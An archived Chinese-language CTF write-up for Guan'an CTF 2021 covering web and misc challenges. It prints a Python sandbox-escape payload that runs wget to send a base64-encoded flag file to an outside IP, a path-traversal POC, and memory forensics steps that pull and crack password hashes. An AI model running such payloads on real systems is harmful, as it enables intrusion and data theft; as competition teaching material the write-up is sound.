---
title: 观安CTF 2021 WriteUp
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/guanan2021wp
published_at: '2021-09-05'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- 观安
summary: WEB Baby Calc 通过测试发现该环境为python3沙盒逃逸 通过网上公开的POC发现存在代码执行，但是无法回显 尝试反弹SHELL均失败 发现系统不存在curl命令，但存在wget通过wget命令携带回显带出到vps
  如下图使用wget，把命令包含在``中在使用base64带到vps中 expr=__imp...
license: 版权归原作者所有
content_hash: sha256:0a7d9e27ff0c357766af1c01646227a2af8708060a8eac4670305497ea7f0b23
---

> **原文标题**：观安CTF 2021 WriteUp
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/guanan2021wp>
> **发布日期**：2021-09-05 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# WEB[⌗](#web)

## Baby Calc[⌗](#baby-calc)

> 通过测试发现该环境为python3沙盒逃逸
> 通过网上公开的POC发现存在代码执行，但是无法回显
> 尝试反弹SHELL均失败
> 发现系统不存在curl命令，但存在wget通过wget命令携带回显带出到vps

如下图使用wget，把命令包含在``中在使用base64带到vps中

![1](./images/01.webp)

```python
expr=__import__("os").__getattribute__("metsys"[::-1])("wget%20http://49.234.223.23:1234/1.txt?data=`cat%20/flag_is_here|grep%20flag|base64`")
```

vps监听：

![2](./images/02.webp)

## Baby WEB[⌗](#baby-web)

> 题目提供了源代码，查看incloud.php文件，发现57行存在file_put_contents函数，且password未做限制。通过构造poc使password造成任意文件读取漏洞

![-w1134](./images/03.webp)

POC:`1|../../../../../../../../flag|`

```
注册任意用户名，密码为POC，登陆密码为1。
登陆后返回flag
```

![-w552](./images/04.webp)

# Misc[⌗](#misc)

## 老电脑的内存[⌗](#老电脑的内存)

经典的内存取证题目，通过imageinfo来获取该内存镜像的摘要信息

![-w966](./images/05.webp)

查看缓存在内存中的注册表：

![-w996](./images/06.webp)

获取 SAM 表中的用户：

![-w1005](./images/07.webp)

查看内存中系统的密码：

![-w969](./images/08.webp)

CMD5解密

![-w909](./images/09.webp)

通过filescan查找ctf用户下的文件 发现1.png

```
volatility -f Windows\ 7-c0e05742.vmem --profile=Win7SP1x86_23418 filescan | grep ctf
```

![-w1002](./images/10.webp)

将1.png dump下来，查看文件。与密码结合获得flag

![-w915](./images/11.webp)

![-w997](./images/12.webp)

##被加密的wifi
通过分析数据包发现key为88888888

![-w528](./images/13.webp)

通过airdecap-ng命令输入密码解密数据包

![-w695](./images/14.webp)

在已解密的数据包中找到flag

![-w974](./images/15.webp)

## release[⌗](#release)

拿到一张图片，首先使用`binwalk`分离文件，没有发现有用信息

![-w696](./images/16.webp)

通过winhex修改文件高度

![-w813](./images/17.webp)

得到一半flag

![-w805](./images/18.webp)

翻到文件底部发现很多20和09，想到通过二进制生成二维码，将20修改为0，09改为1

![-w854](./images/19.webp)

使用脚本转换为图片，得到二维码

![-w826](./images/20.webp)

扫描得到flag
